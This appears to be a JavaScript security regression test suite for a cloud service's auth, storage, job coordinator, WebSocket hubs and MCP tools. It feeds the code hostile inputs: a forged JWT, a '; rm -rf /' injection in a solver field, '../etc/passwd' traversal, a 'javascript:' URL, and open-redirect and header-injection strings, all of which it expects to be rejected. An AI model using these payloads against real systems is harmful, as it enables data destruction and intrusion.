describe("Control Plane, Auth, Storage, Coordinator, NodeHub, Events & MCP security regressions", () => {
  it("CTL-01 & CTL-22: rejects untrusted JWT iss auto-discovery, enforces allowedAuds, and applies 30s cooldown on forced JWKS refresh", async () => {
    const { verifyAccessJwt, clearJwksCache } = await import("../src/auth.ts");
    clearJwksCache();
    const storage = makeMemoryStorage();
    const publicUrl = new URL("https://spock.example.com/v1/test");

    const { privateKey, publicKey } = await crypto.subtle.generateKey(
      {
        name: "RSASSA-PKCS1-v1_5",
        modulusLength: 2048,
        publicExponent: new Uint8Array([1, 0, 1]),
        hash: "SHA-256",
      },
      true,
      ["sign", "verify"],
    );
    const pubJwk = { ...(await crypto.subtle.exportKey("jwk", publicKey)), kid: "k1" };
    const b64url = (obj) =>
      Buffer.from(JSON.stringify(obj))
        .toString("base64")
        .replace(/=/g, "")
        .replace(/\+/g, "-")
        .replace(/\//g, "_");
    const signJwt = async (payload, kid = "k1", corruptSig = false) => {
      const head = b64url({ alg: "RS256", typ: "JWT", kid });
      const body = b64url(payload);
      const data = new TextEncoder().encode(`${head}.${body}`);
      const sig = new Uint8Array(
        await crypto.subtle.sign("RSASSA-PKCS1-v1_5", privateKey, data),
      );
      if (corruptSig) sig[0] ^= 0xff;
      const sigB64 = Buffer.from(sig)
        .toString("base64")
        .replace(/=/g, "")
        .replace(/\+/g, "-")
        .replace(/\//g, "_");
      return `${head}.${body}.${sigB64}`;
    };

    const nowSec = Math.floor(Date.now() / 1000);
    const evilJwt = await signJwt({
      iss: "https://evil.cloudflareaccess.com",
      aud: ["evil-aud"],
      email: "attacker@evil.com",
      exp: nowSec + 300,
    });

    // Without explicit CF_ACCESS_TEAM_DOMAIN + CF_ACCESS_AUD, untrusted JWT MUST be ignored (no JWKS fetch!) and fail closed 401.
    let fetchCalls = 0;
    const trackingFetch = async () => {
      fetchCalls++;
      return new Response(JSON.stringify({ keys: [pubJwk] }), { status: 200 });
    };
    await assert.rejects(
      () =>
        authenticateRequest(
          new Request(publicUrl, { headers: { "cf-access-jwt-assertion": evilJwt } }),
          {},
          publicUrl,
          storage,
          undefined,
          trackingFetch,
        ),
      (err) => err && err.status === 401,
    );
    assert.equal(fetchCalls, 0, "must never auto-discover JWKS from untrusted JWT iss");

    // Partial config (teamDomain without aud) MUST also fail closed without fetching JWKS.
    await assert.rejects(
      () =>
        authenticateRequest(
          new Request(publicUrl, { headers: { "cf-access-jwt-assertion": evilJwt } }),
          { CF_ACCESS_TEAM_DOMAIN: "evil.cloudflareaccess.com" },
          publicUrl,
          storage,
          undefined,
          trackingFetch,
        ),
      (err) => err && err.status === 401,
    );
    assert.equal(fetchCalls, 0);

    // verifyAccessJwt unconditionally requires non-empty allowedAuds.
    await assert.rejects(
      () => verifyAccessJwt(evilJwt, "evil.cloudflareaccess.com", [], trackingFetch),
      (err) => err && err.status === 401 && /audience/i.test(err.message),
    );
    assert.equal(fetchCalls, 0);

    // Explicit team + aud verifies valid RS256 JWT.
    const validJwt = await signJwt({
      iss: "https://team.cloudflareaccess.com",
      aud: ["aud-prod"],
      email: "admin@spock.cloud",
      exp: nowSec + 300,
    });
    const verified = await authenticateRequest(
      new Request(publicUrl, { headers: { "cf-access-jwt-assertion": validJwt } }),
      { CF_ACCESS_TEAM_DOMAIN: "team.cloudflareaccess.com", CF_ACCESS_AUD: "aud-prod" },
      publicUrl,
      storage,
      undefined,
      trackingFetch,
    );
    assert.equal(verified.authMode, "cloudflare-access");
    assert.equal(verified.user, "admin@spock.cloud");
    assert.equal(fetchCalls, 1);

    // CTL-22: Repeated bad signatures within 30s trigger at most 1 forced JWKS refresh total.
    const badJwt = await signJwt(
      {
        iss: "https://team.cloudflareaccess.com",
        aud: ["aud-prod"],
        email: "admin@spock.cloud",
        exp: nowSec + 300,
      },
      "k1",
      true,
    );
    for (let i = 0; i < 5; i++) {
      await assert.rejects(
        () =>
          verifyAccessJwt(badJwt, "team.cloudflareaccess.com", ["aud-prod"], trackingFetch),
        (err) => err && err.status === 401,
      );
    }
    assert.equal(fetchCalls, 2, "initial fetch (1) + single forced refresh within 30s cooldown (1)");
    clearJwksCache();
  });

  it("CTL-03 & CTL-08: populates scope/githubUserId/allowedRepos on AuthIdentity and enforces DeviceToken expiry", async () => {
    const storage = makeMemoryStorage();
    const publicUrl = new URL("https://spock.example.com/v1/test");

    const userTok = "spock_user_scope_tok";
    const userHash = await sha256Hex(new TextEncoder().encode(userTok));
    await storage.saveDeviceToken(userHash, {
      id: "tok-u1",
      user: "octocat",
      email: "octo@github.com",
      deviceName: "cli",
      createdAt: Date.now(),
      revoked: false,
      scope: "user",
      githubUserId: 99,
      allowedRepos: ["acme/repo-a"],
    });
    const id = await authenticateRequest(
      new Request(publicUrl, { headers: { authorization: `Bearer ${userTok}` } }),
      {},
      publicUrl,
      storage,
    );
    assert.equal(id.scope, "user");
    assert.equal(id.githubUserId, 99);
    assert.deepEqual(id.allowedRepos, ["acme/repo-a"]);

    // Verify default 30-day expiresAt was recorded.
    const full = await storage.lookupDeviceTokenFull(userHash);
    assert.ok(typeof full?.expiresAt === "number" && full.expiresAt > Date.now() + 29 * 86400_000);

    // Expired token is rejected on lookup and authenticateRequest.
    const expTok = "spock_expired_tok";
    const expHash = await sha256Hex(new TextEncoder().encode(expTok));
    await storage.saveDeviceToken(expHash, {
      id: "tok-exp",
      user: "octocat",
      deviceName: "old-cli",
      createdAt: Date.now() - 10_000,
      expiresAt: Date.now() - 1,
      revoked: false,
      scope: "user",
      githubUserId: 99,
    });
    assert.equal(await storage.lookupDeviceTokenFull(expHash), null);
    await assert.rejects(
      () =>
        authenticateRequest(
          new Request(publicUrl, { headers: { authorization: `Bearer ${expTok}` } }),
          {},
          publicUrl,
          storage,
        ),
      (err) => err && err.status === 401,
    );
  });

  it("CTL-04 & watchdog reset: marks partial shard failures as error (HTTP 502) and resets DO watchdog on Tier-1 -> Tier-2 promotion", async () => {
    const storage = makeMemoryStorage();
    const alarmSetTimes = [];
    const kv = new Map();
    const alarmStorage = {
      async put(k, v) { kv.set(k, v); },
      async get(k) { return kv.get(k); },
      async delete(k) { kv.delete(k); },
      async setAlarm(t) { alarmSetTimes.push(Number(t)); },
      async deleteAlarm() {},
    };

    const jobId = "job-partial-fail";
    await storage.createJob({
      id: jobId,
      kind: "test",
      spec: "spec/demo.spock",
      testName: "t",
      user: "alice",
      shardsRequested: 2,
    });
    const core = new JobCoordinatorCore({
      storage,
      publish: () => {},
      alarmStorage,
      dispatchShard: async (_runner, shardReq) => {
        if (shardReq.seed_start === 0) {
          return new Response(
            JSON.stringify({
              result: {
                spec: "spec/demo.spock",
                name: "t",
                model: "M",
                runtime: "wasm",
                entry: "main",
                mode: "dst",
                passed: true,
                expected: "ok",
                actual: "ok",
                seeds_run: 5,
                failed_seed: null,
                seconds: 0.1,
                seeds_per_sec: 50,
                actions_covered: 1,
                actions_total: 1,
                fields_covered: 1,
                fields_total: 1,
                missing_actions: [],
                missing_fields: [],
              },
              seed_start: 0,
              seed_end: 5,
              elapsed_ms: 100,
              runner_id: "r-0",
              exit_code: 0,
            }),
            { status: 200 },
          );
        }
        return new Response("container crashed", { status: 500 });
      },
    });
    const out = await core.run({
      jobId,
      body: {
        files: [{ path: "spec/demo.spock", hash: "a".repeat(64) }],
        spec: "spec/demo.spock",
        test_name: "t",
        seed_start: 0,
        seed_end: 10,
      },
      shards: [
        { index: 0, seed_start: 0, seed_end: 5 },
        { index: 1, seed_start: 5, seed_end: 10 },
      ],
      effectiveInstanceType: "standard-1",
      poolTag: "",
      cwasmSnapId: null,
      shardTimeoutMs: 60_000,
      stopOnFail: true,
      started: Date.now(),
    });
    assert.equal(out.ok, false);
    assert.equal(out.status, 502);
    assert.match(String(out.payload.error), /shard 1/);
    const job = await storage.getJob(jobId);
    assert.equal(job?.status, "error");

    // Tier-1 -> Tier-2 promotion resets DO watchdog alarm.
    alarmSetTimes.length = 0;
    const promoJobId = "job-promo";
    await storage.createJob({
      id: promoJobId,
      kind: "test",
      spec: "spec/demo.spock",
      testName: "t",
      user: "alice",
      shardsRequested: 1,
      executionTier: "tier1-dynamic",
    });
    const promoCore = new JobCoordinatorCore({
      storage,
      publish: () => {},
      alarmStorage,
      dispatchTier1Shard: async () => ({ ok: false, promotable: true, reason: "OOM" }),
      dispatchShard: async () =>
        new Response(
          JSON.stringify({
            result: {
              spec: "spec/demo.spock",
              name: "t",
              model: "M",
              runtime: "wasm",
              entry: "main",
              mode: "dst",
              passed: true,
              expected: "ok",
              actual: "ok",
              seeds_run: 5,
              failed_seed: null,
              seconds: 0.1,
              seeds_per_sec: 50,
              actions_covered: 1,
              actions_total: 1,
              fields_covered: 1,
              fields_total: 1,
              missing_actions: [],
              missing_fields: [],
            },
            seed_start: 0,
            seed_end: 5,
            elapsed_ms: 50,
            runner_id: "r-t2",
            exit_code: 0,
          }),
          { status: 200 },
        ),
    });
    const promoOut = await promoCore.run({
      jobId: promoJobId,
      body: {
        files: [{ path: "spec/demo.spock", hash: "a".repeat(64) }],
        spec: "spec/demo.spock",
        test_name: "t",
        seed_start: 0,
        seed_end: 5,
      },
      shards: [{ index: 0, seed_start: 0, seed_end: 5 }],
      effectiveInstanceType: "standard-1",
      poolTag: "",
      cwasmSnapId: null,
      shardTimeoutMs: 60_000,
      stopOnFail: true,
      started: Date.now(),
      tier1: {
        wasmHash: "b".repeat(64),
        specHash: "a".repeat(64),
        specPath: "spec/demo.spock",
        testConfig: { name: "t", model: "M", runtime: "wasm", entry: "main", mode: "dst", expect: "ok", steps: 10, seeds: 5 },
      },
    });
    assert.equal(promoOut.ok, true);
    assert.equal(alarmSetTimes.length, 2, "watchdog alarm must be reset upon Tier-1 -> Tier-2 promotion");
  });

  it("CTL-05, CTL-09, WEB-02, WEB-03, WEB-04 & protocol validation helpers", async () => {
    const {
      GITHUB_REPO_RE,
      SAFE_SNAPSHOT_ID_RE,
      extractWebhookPrNumber,
      isSameOriginWebSocket,
      isValidGithubPrUrl,
      readCookie,
      sanitizePortalNext,
      verifyCsrfOriginOrReferer,
    } = await import("../src/protocol.ts");

    // CTL-05: operator precedence fix in webhook PR number extraction
    assert.equal(extractWebhookPrNumber({ pull_request: { number: 42 } }), 42);
    assert.equal(extractWebhookPrNumber({ issue: { number: 7, pull_request: { url: "..." } } }), 7);
    assert.equal(extractWebhookPrNumber({ issue: { number: 7 } }), undefined);
    assert.equal(extractWebhookPrNumber({ check_suite: { pull_requests: [{ number: 99 }] } }), 99);

    // CTL-09: tightened GITHUB_REPO_RE
    assert.equal(GITHUB_REPO_RE.test("acme/raft-kv"), true);
    assert.equal(GITHUB_REPO_RE.test("my-org/my.repo_1"), true);
    assert.equal(GITHUB_REPO_RE.test("./repo"), false);
    assert.equal(GITHUB_REPO_RE.test("../repo"), false);
    assert.equal(GITHUB_REPO_RE.test("owner/."), false);
    assert.equal(GITHUB_REPO_RE.test("owner/.."), false);
    assert.equal(GITHUB_REPO_RE.test("../.."), false);

    // WEB-02: sanitizePortalNext
    assert.equal(sanitizePortalNext("/repos/acme?tab=1#top", "/"), "/repos/acme?tab=1#top");
    assert.equal(sanitizePortalNext("//evil.com/phish", "/"), "/");
    assert.equal(sanitizePortalNext("/\\evil.com", "/"), "/");
    assert.equal(sanitizePortalNext("/foo\r\nSet-Cookie: a=1", "/"), "/");
    assert.equal(sanitizePortalNext("https://evil.com", "/"), "/");
    assert.equal(sanitizePortalNext("/api/me", "/"), "/");
    assert.equal(sanitizePortalNext("/v1/jobs", "/"), "/");

    // readCookie malformed percent-encoding does not throw
    assert.equal(readCookie("a=1; spock_gh_session=%E0%A4%A; b=2", "spock_gh_session"), null);
    assert.equal(readCookie("spock_gh_session=ok%20val", "spock_gh_session"), "ok val");

    // pr_url validation
    assert.equal(isValidGithubPrUrl("https://github.com/acme/repo/pull/12"), true);
    assert.equal(isValidGithubPrUrl("javascript:alert(1)"), false);
    assert.equal(isValidGithubPrUrl("http://github.com/acme/repo/pull/12"), false);
    assert.equal(isValidGithubPrUrl("https://evil.com/acme/repo/pull/12"), false);

    // WS Origin check + CSRF Origin/Referer check
    assert.equal(
      isSameOriginWebSocket(new Request("https://spock.cloud/ws", { headers: { origin: "https://spock.cloud" } })),
      true,
    );
    assert.equal(
      isSameOriginWebSocket(new Request("https://spock.cloud/ws", { headers: { origin: "https://evil.example" } })),
      false,
    );
    assert.equal(
      verifyCsrfOriginOrReferer(new Request("https://spock.cloud/api/repos", { method: "POST", headers: { origin: "https://spock.cloud" } })).ok,
      true,
    );
    assert.equal(
      verifyCsrfOriginOrReferer(new Request("https://spock.cloud/api/repos", { method: "POST", headers: { origin: "https://evil.example" } })).ok,
      false,
    );
    assert.equal(
      verifyCsrfOriginOrReferer(new Request("https://spock.cloud/api/repos", { method: "POST" })).ok,
      false,
    );

    // Snapshot ID format & partitionSeeds flooring
    assert.equal(SAFE_SNAPSHOT_ID_RE.test("snap-abcd1234-ef56"), true);
    assert.equal(SAFE_SNAPSHOT_ID_RE.test("../etc/passwd"), false);
    assert.equal(SAFE_SNAPSHOT_ID_RE.test("short"), false);
    const floored = partitionSeeds(0, 10, 2.9, 4.7);
    assert.equal(floored.length, 2);
    assert.equal(floored[0].seed_start, 0);
    assert.equal(floored[1].seed_end, 10);
  });

  it("CTL-06 & CTL-18 & MCP hardening: sanitizes campaign status state/findings, enforces finding visibility, validates JSON-RPC/triage/prove/size limits", async () => {
    const storage = makeMemoryStorage();
    await storage.createCampaign({
      id: "camp-sec",
      repo: "acme/app",
      baseSha: "a".repeat(40),
      visibility: "public",
      user: "alice",
    });
    const baseFinding = {
      campaignId: "camp-sec",
      repo: "acme/app",
      baseSha: "a".repeat(40),
      severity: "high",
      ecosystem: "rust",
      visibility: "public",
      reproCmd: "cargo test",
      reproFiles: ["tests/t.rs"],
      fixFiles: ["src/lib.rs"],
      r2Prefix: "findings/x",
      hasBundle: false,
      user: "alice",
      createdAt: 1000,
      updatedAt: 1000,
    };
    await storage.createFinding({ ...baseFinding, id: "f-ver", bugSlug: "bug-1", title: "Verified", status: "verified", dedupKey: "dk1" });
    await storage.createFinding({ ...baseFinding, id: "f-rej", bugSlug: "bug-2", title: "Rejected", status: "rejected", dedupKey: "dk2" });
    await storage.createFinding({ ...baseFinding, id: "f-pend", bugSlug: "bug-3", title: "Pending", status: "pending_verify", dedupKey: "dk3" });

    let capturedProve = null;
    const userDeps = {
      storage,
      version: "0.17.0",
      runtimes: ["wasm"],
      user: "alice",
      scope: "user",
      allowedRepos: new Set(["acme/app"]),
      getCampaignStatus: async () => ({
        campaign: {
          id: "camp-sec",
          repo: "acme/app",
          model: "@cf/secret-model",
          budgetUsd: 5.0,
          spentUsd: 1.2,
          inputTokens: 9999,
          outputTokens: 1234,
          status: "running",
        },
        state: {
          status: "running",
          iteration: 3,
          maxIterations: 40,
          model: "@cf/secret-model",
          gatewayId: "internal-gw",
          budgetUsd: 5.0,
          spentUsd: 1.2,
          inputTokens: 9999,
          outputTokens: 1234,
          reasoningEffort: "high",
          temperature: 0.3,
          topP: 0.9,
          repoArtifactHash: "r".repeat(64),
          vendorArtifactHash: "v".repeat(64),
          nodeOwnerKey: "gh:99",
          summary: "exploring",
        },
        findings: await storage.listFindings({ campaignId: "camp-sec" }),
      }),
      runInlineCommand: async (_kind, input) => {
        capturedProve = input;
        return {
          jobId: "j1",
          response: { exit_code: 0, stdout: "ok", stderr: "", elapsed_ms: 1, runner_id: "r1" },
        };
      },
    };

    // 1. Non-object JSON-RPC body returns -32600
    for (const raw of ["null", "[]", '"hello"', "42"]) {
      const r = await handleMcpRequest(
        new Request("http://127.0.0.1/mcp", { method: "POST", body: raw }),
        userDeps,
      ).then((res) => res.json());
      assert.equal(r.error?.code, -32600, `body ${raw} must return -32600`);
    }

    // 2. spock_cloud_campaign_status sanitizes out.state & out.campaign & filters out.findings
    const stRes = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          method: "tools/call",
          params: { name: "spock_cloud_campaign_status", arguments: { campaign_id: "camp-sec" } },
        }),
      }),
      userDeps,
    ).then((r) => r.json());
    const stPayload = JSON.parse(stRes.result.content[0].text);
    assert.equal(stPayload.state.status, "running");
    assert.equal(stPayload.state.iteration, 3);
    assert.equal(stPayload.state.summary, "exploring");
    for (const secretKey of [
      "model",
      "gatewayId",
      "budgetUsd",
      "spentUsd",
      "inputTokens",
      "outputTokens",
      "reasoningEffort",
      "temperature",
      "topP",
      "repoArtifactHash",
      "vendorArtifactHash",
      "nodeOwnerKey",
    ]) {
      assert.equal(stPayload.state[secretKey], undefined, `state must not leak ${secretKey}`);
    }
    assert.equal(stPayload.campaign.inputTokens, undefined);
    assert.equal(stPayload.campaign.outputTokens, undefined);
    assert.equal(stPayload.findings.length, 1);
    assert.equal(stPayload.findings[0].id, "f-ver");

    // 3. spock_cloud_finding_get hides rejected & pending_verify for user scope
    for (const hiddenId of ["f-rej", "f-pend"]) {
      const gRes = await handleMcpRequest(
        new Request("http://127.0.0.1/mcp", {
          method: "POST",
          body: JSON.stringify({
            jsonrpc: "2.0",
            id: 2,
            method: "tools/call",
            params: { name: "spock_cloud_finding_get", arguments: { finding_id: hiddenId } },
          }),
        }),
        userDeps,
      ).then((r) => r.json());
      assert.equal(gRes.result.isError, true, `user scope must not read ${hiddenId}`);
    }

    // 4. spock_cloud_prove validates solver & clamps timeout to [1, 120]
    const badSolver = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 3,
          method: "tools/call",
          params: {
            name: "spock_cloud_prove",
            arguments: { source: "model M {}", solver: "; rm -rf /" },
          },
        }),
      }),
      userDeps,
    ).then((r) => r.json());
    assert.equal(badSolver.result.isError, true);

    await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 4,
          method: "tools/call",
          params: {
            name: "spock_cloud_prove",
            arguments: { source: "model M {}", solver: "z3", timeout: 9999 },
          },
        }),
      }),
      userDeps,
    );
    assert.equal(capturedProve.timeout, 120);
    assert.equal(capturedProve.solver, "z3");

    // 5. Operator spock_cloud_finding_triage rejects invalid status & non-GitHub pr_url
    const opDeps = { ...userDeps, scope: "operator", allowedRepos: undefined };
    const badStatus = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 5,
          method: "tools/call",
          params: {
            name: "spock_cloud_finding_triage",
            arguments: { finding_id: "f-ver", status: "verified" },
          },
        }),
      }),
      opDeps,
    ).then((r) => r.json());
    assert.equal(badStatus.result.isError, true);

    const badPrUrl = await handleMcpRequest(
      new Request("http://127.0.0.1/mcp", {
        method: "POST",
        body: JSON.stringify({
          jsonrpc: "2.0",
          id: 6,
          method: "tools/call",
          params: {
            name: "spock_cloud_finding_triage",
            arguments: { finding_id: "f-ver", pr_url: "javascript:alert(1)" },
          },
        }),
      }),
      opDeps,
    ).then((r) => r.json());
    assert.equal(badPrUrl.result.isError, true);
  });

  it("CTL-11..14 storage: secondary finding indexes, cursor pagination >1000 logs, cancelled-job guard, logSeq seeding, atomic dedup & CAS analytics", async () => {
    const jobsTable = new MemoryKeystoneTable();
    const findingsTable = new MemoryKeystoneTable();
    const configTable = new MemoryKeystoneTable();
    const tokensTable = new MemoryKeystoneTable();
    const storage = new SpockStorage({
      artifacts: new MemoryKeystoneTable(),
      jobs: jobsTable,
      tokens: tokensTable,
      snapshots: new MemoryKeystoneTable(),
      config: configTable,
      campaigns: new MemoryKeystoneTable(),
      findings: findingsTable,
    });

    // 1. Cancelled job is NEVER resurrected in `active` by late updateJobProgress or overwritten by finishJob.
    await storage.createJob({
      id: "j-cancel",
      kind: "test",
      spec: "s.spock",
      user: "alice",
      shardsRequested: 4,
    });
    await storage.cancelJob("j-cancel", "user cancel");
    await storage.updateJobProgress("j-cancel", { shardsCompleted: 2, runnerIds: ["r1"] });
    const finishedAfterCancel = await storage.finishJob("j-cancel", {
      status: "passed",
      shardsCompleted: 4,
      wallMs: 100,
      runnerIds: ["r1"],
      summary: "ok",
    });
    assert.equal(finishedAfterCancel, null);
    assert.equal((await storage.getJob("j-cancel"))?.status, "cancelled");
    assert.equal((await storage.listActiveJobs(10)).some((j) => j.id === "j-cancel"), false);

    // 2. Fresh SpockStorage instance seeds logSeqs from existing highest seq (no overwrite) and getJobLogs paginates > 1000.
    for (let i = 0; i < 1050; i++) {
      await storage.appendLog("j-logs", "info", "r0", `line-${i}`);
    }
    const freshStorage = new SpockStorage({
      artifacts: new MemoryKeystoneTable(),
      jobs: jobsTable,
      tokens: tokensTable,
      config: configTable,
      findings: findingsTable,
    });
    const nextEntry = await freshStorage.appendLog("j-logs", "info", "r0", "after-restart");
    assert.equal(nextEntry.seq, 1051);
    const tailLogs = await freshStorage.getJobLogs("j-logs", 1045, 20);
    assert.equal(tailLogs.length, 6);
    assert.equal(tailLogs[tailLogs.length - 1].seq, 1051);
    assert.equal(tailLogs[tailLogs.length - 1].message, "after-restart");

    // 3. Secondary finding indexes + status transitions + atomic dedup claim
    const c1 = await storage.claimFindingDedupKey("dk-atomic", "f-1");
    const c2 = await storage.claimFindingDedupKey("dk-atomic", "f-2");
    assert.equal(c1.claimed, true);
    assert.equal(c2.claimed, false);
    assert.equal(c2.existingId, "f-1");

    await storage.createFinding(
      {
        id: "f-1",
        campaignId: "camp-idx",
        repo: "Acme/Widget",
        baseSha: "a".repeat(40),
        bugSlug: "idx-bug",
        title: "Indexed bug",
        severity: "high",
        ecosystem: "rust",
        visibility: "public",
        status: "verifying",
        dedupKey: "dk-atomic",
        reproCmd: "cargo test",
        reproFiles: ["t.rs"],
        fixFiles: ["lib.rs"],
        r2Prefix: "findings/f-1",
        hasBundle: false,
        user: "alice",
        createdAt: 1000,
        updatedAt: 1000,
      },
      { dedupClaimed: true },
    );
    assert.equal((await storage.listFindings({ repo: "acme/widget" })).length, 1);
    assert.equal((await storage.listFindings({ campaignId: "camp-idx" })).length, 1);
    assert.equal((await storage.listFindings({ status: "verifying" })).length, 1);

    // Transition status verifying -> verified removes stale verifying index entry.
    await storage.updateFinding("f-1", { status: "verified" });
    assert.equal((await storage.listFindings({ status: "verifying" })).length, 0);
    assert.equal((await storage.listFindings({ status: "verified" })).length, 1);

    // CLI device auth writes TTL = 10 minutes on both keys.
    await storage.putCliDeviceAuth({
      deviceCode: "dev-ttl",
      userCode: "ABCD-1234",
      deviceName: "cli",
      status: "pending",
      createdAt: Date.now(),
      expiresAt: Date.now() + 600_000,
    });
    assert.equal(tokensTable.getRowMetaForTest(["cli_device", "dev-ttl"])?.ttlMs, 10 * 60 * 1000);
    assert.equal(tokensTable.getRowMetaForTest(["cli_user_code", "ABCD-1234"])?.ttlMs, 10 * 60 * 1000);
  });

  it("CTL-08 & NodeHub/EventHub DO hardening: token revocation (4001), ws identity matching, metadata clamping, and WS Origin check", async () => {
    const { registerHooks } = await import("node:module");
    const hooks = registerHooks({
      resolve(specifier, context, nextResolve) {
        if (specifier === "cloudflare:workers") {
          return {
            shortCircuit: true,
            url: "data:text/javascript,export class DurableObject { constructor(ctx, env) { this.ctx = ctx; this.env = env; } }",
          };
        }
        return nextResolve(specifier, context);
      },
    });

    const origWebSocketPair = globalThis.WebSocketPair;
    const origResponse = globalThis.Response;
    class FakeWs {
      constructor() {
        this.attachment = null;
        this.sent = [];
        this.closedWith = null;
        this.throwOnSend = false;
        this._waiters = [];
      }
      serializeAttachment(v) { this.attachment = structuredClone(v); }
      deserializeAttachment() { return this.attachment ? structuredClone(this.attachment) : null; }
      send(msg) {
        if (this.throwOnSend) throw new Error("socket broken");
        this.sent.push(msg);
        const w = this._waiters.splice(0);
        for (const fn of w) fn(msg);
      }
      nextSent() {
        return new Promise((resolve) => this._waiters.push(resolve));
      }
      close(code, reason) { this.closedWith = { code, reason }; }
    }
    globalThis.WebSocketPair = class {
      constructor() {
        this[0] = new FakeWs();
        this[1] = new FakeWs();
      }
    };
    // Allow status 101 in Node Response for DO WS upgrade tests
    globalThis.Response = class extends origResponse {
      constructor(body, init) {
        if (init && init.status === 101) {
          super(null, { status: 200 });
          this._wsStatus = 101;
          this.webSocket = init.webSocket;
          return;
        }
        super(body, init);
      }
      get status() {
        return this._wsStatus ?? super.status;
      }
    };

    try {
      const { NodeHub } = await import("../src/node_hub.ts");
      const { EventHub } = await import("../src/events.ts");

      // Fake DO ctx supporting WebSocket tags
      const makeCtx = () => {
        const sockets = [];
        return {
          sockets,
          acceptWebSocket(ws, tags = []) {
            sockets.push({ ws, tags });
          },
          getWebSockets(tag) {
            return sockets
              .filter((s) => !s.ws.closedWith && (!tag || s.tags.includes(tag)))
              .map((s) => s.ws);
          },
        };
      };

      const ctx = makeCtx();
      const hub = new NodeHub(ctx, {});

      // Connect WS with oversized node_id & token_id
      const longNodeId = "n".repeat(200);
      const upg = await hub.fetch(
        new Request(
          `https://spock.cloud/ws/node?node_id=${longNodeId}&name=${"x".repeat(300)}&token_id=tok-revoke-1`,
          { headers: { upgrade: "websocket" } },
        ),
      );
      assert.equal(upg.status, 101);
      assert.equal(ctx.sockets.length, 1);
      const serverWs = ctx.sockets[0].ws;
      assert.equal(serverWs.deserializeAttachment().nodeId.length, 64, "nodeId must be clamped");
      assert.equal(serverWs.deserializeAttachment().name.length, 128, "name must be clamped");
      assert.ok(ctx.sockets[0].tags.includes("tok:tok-revoke-1"), "WS must be tagged with tok:<tokenId>");

      // Malformed non-object WS messages do not crash
      await hub.webSocketMessage(serverWs, "null");
      await hub.webSocketMessage(serverWs, "[]");
      await hub.webSocketMessage(serverWs, "123");

      // Connect second node and verify spoofing rpc_result from another WS is ignored
      await hub.fetch(
        new Request("https://spock.cloud/ws/node?node_id=node-2&token_id=tok-2", {
          headers: { upgrade: "websocket" },
        }),
      );
      const otherWs = ctx.sockets[1].ws;
      const rpcMsgPromise = serverWs.nextSent();
      const rpcPromise = hub.fetch(
        new Request("http://nodehub/rpc", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ node_id: "n".repeat(64), method: "ping", timeout_ms: 5000 }),
        }),
      );
      const sentRpc = JSON.parse(await rpcMsgPromise);
      assert.equal(sentRpc.type, "rpc");
      // Spoof from otherWs must be ignored
      await hub.webSocketMessage(
        otherWs,
        JSON.stringify({ type: "rpc_result", call_id: sentRpc.call_id, ok: true, data: "spoofed" }),
      );
      // Real response from serverWs resolves it
      await hub.webSocketMessage(
        serverWs,
        JSON.stringify({ type: "rpc_result", call_id: sentRpc.call_id, ok: true, data: "legit" }),
      );
      const rpcResp = await (await rpcPromise).json();
      assert.equal(rpcResp.ok, true);
      assert.equal(rpcResp.data, "legit");

      // Synchronous ws.send throw rejects cleanly and decrements busyCount
      serverWs.throwOnSend = true;
      const brokenResp = await hub.fetch(
        new Request("http://nodehub/rpc", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ node_id: "n".repeat(64), method: "ping", timeout_ms: 5000 }),
        }),
      );
      assert.equal(brokenResp.status, 504);
      assert.equal(serverWs.deserializeAttachment().busyCount, 0);
      serverWs.throwOnSend = false;

      // POST /revoke-token closes matching socket with 4001 and leaves other token's socket open
      const revRes = await hub.fetch(
        new Request("http://nodehub/revoke-token", {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({ token_id: "tok-revoke-1" }),
        }),
      );
      const revJson = await revRes.json();
      assert.equal(revJson.ok, true);
      assert.equal(revJson.closed, 1);
      assert.deepEqual(serverWs.closedWith, { code: 4001, reason: "token revoked" });
      assert.equal(otherWs.closedWith, null);

      // EventHub rejects cross-origin WS upgrade with 403 and accepts same-origin
      const evCtx = makeCtx();
      const evHub = new EventHub(evCtx, {});
      const crossRes = await evHub.fetch(
        new Request("https://spock.cloud/ws", {
          headers: { upgrade: "websocket", origin: "https://evil.example" },
        }),
      );
      assert.equal(crossRes.status, 403);
      const sameRes = await evHub.fetch(
        new Request("https://spock.cloud/ws", {
          headers: { upgrade: "websocket", origin: "https://spock.cloud" },
        }),
      );
      assert.equal(sameRes.status, 101);
    } finally {
      globalThis.WebSocketPair = origWebSocketPair;
      globalThis.Response = origResponse;
      hooks.deregister();
    }
  });

  it("Control-plane route wiring invariants in cloud/src/index.ts (CTL-02, CTL-07, CTL-09, CLI-04, CLI-15, RUN-01, WEB-09/16)", () => {
    const src = readFileSync(resolve(import.meta.dirname, "../src/index.ts"), "utf8");
    // WEB-09: /campaigns/:id/start must be registered BEFORE /campaigns/:id/:action
    const startIdx = src.indexOf('portalApi.post("/campaigns/:id/start"');
    const actionIdx = src.indexOf('portalApi.post("/campaigns/:id/:action"');
    assert.ok(startIdx > 0 && actionIdx > 0 && startIdx < actionIdx, "/campaigns/:id/start must precede :action");
    // RUN-01 edge: raw cwasm uploads rejected
    assert.match(src, /rawKind === "cwasm"/);
    // CTL-09: vetPublicGithubRepo must not silently swallow errors via .catch(() => null)
    assert.equal(src.includes("vetPublicGithubRepo(repo, baseSha).catch(() => null)"), false);
    // CTL-02 & CLI-04 & CLI-15: publicApp /v1/* explicit allowlist & /health validates Authorization
    assert.match(src, /job\.user !== tokenRec\.user/);
    assert.match(src, /visibility: "private"/);
    assert.match(src, /auth_required: true/);
    // Security headers + CSRF middleware mounted on both apps
    assert.match(src, /X-Frame-Options/);
    assert.match(src, /frame-ancestors 'none'/);
    assert.match(src, /app\.use\("\*", csrfProtectionMiddleware\)/);
    assert.match(src, /publicApp\.use\("\*", csrfProtectionMiddleware\)/);
    // Sanitized 500 error handler
    assert.match(src, /error: "internal server error"/);
  });
});

